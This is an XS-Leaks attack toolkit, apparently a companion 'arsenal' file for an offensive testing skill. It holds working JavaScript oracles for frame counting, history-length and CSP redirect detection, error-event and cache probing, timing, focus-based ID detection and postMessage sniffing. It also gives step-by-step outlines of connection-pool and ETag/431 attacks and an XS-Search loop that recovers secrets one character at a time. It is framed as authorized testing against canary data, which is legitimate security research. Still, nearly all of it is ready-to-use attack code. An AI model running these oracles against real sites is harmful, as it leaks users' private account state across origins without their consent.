# godmode-xs-leaks arsenal

PoC building blocks for each oracle in [SKILL.md](SKILL.md). Host them on an origin you control, run them in a browser logged in to your own test account, and calibrate on state A vs state B before claiming a leak. Every snippet is a skeleton: tune delays and thresholds per target.

> Authorized testing only. Point these at your own test accounts and planted canary data.

## Calibration harness

```html
<!-- Run the same oracle N times and report the distribution -->
<script>
async function calibrate(oracle, url, runs = 15) {
  const out = [];
  for (let i = 0; i < runs; i++) out.push(await oracle(url));
  console.table(out);
  return out;
}
const sleep = ms => new Promise(r => setTimeout(r, ms));
</script>
```

## Frame counting (`window.length`)

```js
// Popup variant: survives SameSite=Lax and framing protection; blocked by COOP
async function frameCount(url, waitMs = 2000) {
  const w = window.open(url);          // needs a user gesture for the first open
  await sleep(waitMs);
  const n = w.length;                   // cross-origin readable unless COOP severs the reference
  w.close();
  return n;
}

// Sampling variant: records how the frame count evolves while the page loads
async function frameTimeline(w, ms = 6000, step = 60) {
  const seen = [];
  for (let t = 0; t < ms; t += step) { seen.push(w.length); await sleep(step); }
  return seen.join(',');
}

// iframe variant: needs the session cookie to reach iframes (SameSite=None) and no framing protection
function iframeCount(url) {
  return new Promise(res => {
    const f = document.createElement('iframe');
    f.src = url; f.style.display = 'none';
    f.onload = () => setTimeout(() => { res(f.contentWindow.length); f.remove(); }, 500);
    document.body.appendChild(f);
  });
}
```

## Navigation / redirect detection

```js
// history.length on a window you control (blocked by COOP on the target)
async function historyDelta(url) {
  const w = window.open('/blank.html');            // same-origin page you host
  await sleep(300);
  const base = w.history.length;
  w.location = url;                                 // cross-origin navigation
  await sleep(1500);
  w.location = location.origin + '/blank.html';     // come back so history is readable
  await sleep(500);
  const delta = w.history.length - base;            // extra entries => extra navigations/redirects
  w.close();
  return delta;
}
```

```html
<!-- CSP connect-src violation: fires if the response redirects away from the allowed origin.
     Needs cookies on fetch (SameSite=None). For Lax cookies use form-action + a GET form (not Firefox). -->
<meta http-equiv="Content-Security-Policy" content="connect-src https://target.example">
<script>
document.addEventListener('securitypolicyviolation', e => console.log('redirected to', e.blockedURI));
fetch('https://target.example/account', { mode: 'no-cors', credentials: 'include' });
</script>
```

```js
// Download detection (Content-Disposition: attachment keeps the window on your origin).
// Open via a sandboxed iframe's window so the download itself is suppressed.
// Then test whether reading w.origin throws: no throw => still same-origin => download happened.
function stillOurs(w) { try { void w.origin; return true; } catch { return false; } }
```

## Error events

```js
// 200 vs 4xx/5xx on a cross-origin subresource. Needs the cookie to reach subresources.
function probeError(url) {
  return new Promise(res => {
    const s = document.createElement('script');
    s.src = url;
    s.onload = () => { s.remove(); res('load'); };
    s.onerror = () => { s.remove(); res('error'); };
    document.head.appendChild(s);
  });
}
// Variants: <img>, <link rel=stylesheet>, <object data>. CORP blocks the no-cors load entirely.
```

## Cache probing

```js
// 1. evict: a reload fetch aborted mid-flight, or a no-cors POST to the same URL
async function evict(url) {
  const c = new AbortController();
  fetch(url, { cache: 'reload', mode: 'no-cors', credentials: 'include', signal: c.signal }).catch(() => {});
  await sleep(3); c.abort();
}
// 2. let the target page load (window.open / iframe) so it caches a state-dependent subresource
// 3. probe with a short abort: finishing before the abort => served from cache
async function isCached(url, budgetMs = 9) {
  const c = new AbortController();
  const t = setTimeout(() => c.abort(), budgetMs);
  try {
    await fetch(url, { mode: 'no-cors', credentials: 'include', signal: c.signal, cache: 'force-cache' });
    clearTimeout(t); return true;
  } catch { return false; }
}
// Partitioned caches (Chrome 86+, Firefox 85+) key entries by top-level site: this only works when
// the probing page is same-site with the target (e.g. a user-content subdomain).
```

## Timing

```js
async function loadTime(url) {
  const t0 = performance.now();
  await probeError(url);                 // any load/error event works as the stop signal
  return performance.now() - t0;
}
// Report medians over many runs; jitter dominates single measurements.
```

## Connection-pool priority (redirect host leak, Chromium)

Outline from Abello's 2025 write-up; build and tune it yourself against a lab first.

```text
1. Hold ~255 sockets open to attacker hosts that never finish responding (sleep endpoints on many subdomains).
2. Trigger the target flow (e.g. window.open of a login URL that redirects by role); free one socket so the
   first request completes and the redirect is queued.
3. Queue a request to a guess host (e.g. ajj.attacker.example) at the same priority, plus one host that always
   sorts lower (0000000.attacker.example).
4. Free one more socket. Chromium picks the lexicographically lower host first:
   - guess request stalls     -> redirect host sorts before the guess
   - guess request completes  -> redirect host sorts after the guess
5. Binary search over characters to recover the hostname (author: full subdomain in ~70 s in the lab).
```

## ETag length + 431 (Kaneko, 2025)

```text
Preconditions: per-user response whose ETag length depends on state (jshttp/etag puts the hex body size
in the ETag), a server header limit (Node default maxHeaderSize 16 KiB), a Chromium victim, and a way to
inflate the victim's data (CSRF create endpoint) so hit/miss straddle a hex digit boundary.

1. CSRF-create notes until hit size >= 0x1000 and miss size <= 0xfff (ETag one char longer on a hit).
2. Open window w on your page. Navigate w to the search URL twice; the second visit sends If-None-Match.
3. Pad the search URL so request headers equal the limit for a miss; a hit then gets 431.
4. Return w to your origin and read w.history.length: +2 on a 431 (failed same-URL navigation replaces
   the entry), +3 otherwise.
5. Binary-search the padding once, then test one character per round; recycle windows at 50 entries.
```

## ID attribute / focus

```js
function idExists(url, id) {
  return new Promise(res => {
    let hit = false;
    window.onblur = () => { hit = true; };
    const f = document.createElement('iframe');
    f.src = url + '#' + encodeURIComponent(id);
    f.onload = () => setTimeout(() => { f.remove(); window.onblur = null; res(hit); }, 800);
    document.body.appendChild(f);
    window.focus();
  });
}
// Chromium; the wiki notes it does not seem to work in Firefox.
```

## postMessage broadcast

```js
// Does the target message its opener on load? What does it send?
const w = window.open('https://target.example/widget');
window.addEventListener('message', e => {
  if (e.source === w) console.log('from', e.origin, JSON.stringify(e.data).slice(0, 200));
});
```

## XS-Search loop

```js
// Generic driver: extend a known prefix of a planted canary one character at a time.
const alphabet = 'abcdefghijklmnopqrstuvwxyz0123456789-_';
async function xsSearch(oracle, mkUrl, prefix = 'gm-canary-', maxLen = 6) {
  for (let i = 0; i < maxLen; i++) {
    let found = null;
    for (const c of alphabet) {
      if (await oracle(mkUrl(prefix + c))) { found = c; break; }
      await sleep(150);                    // throttle
    }
    if (!found) break;
    prefix += found;
    console.log('prefix', prefix);
  }
  return prefix;
}
```
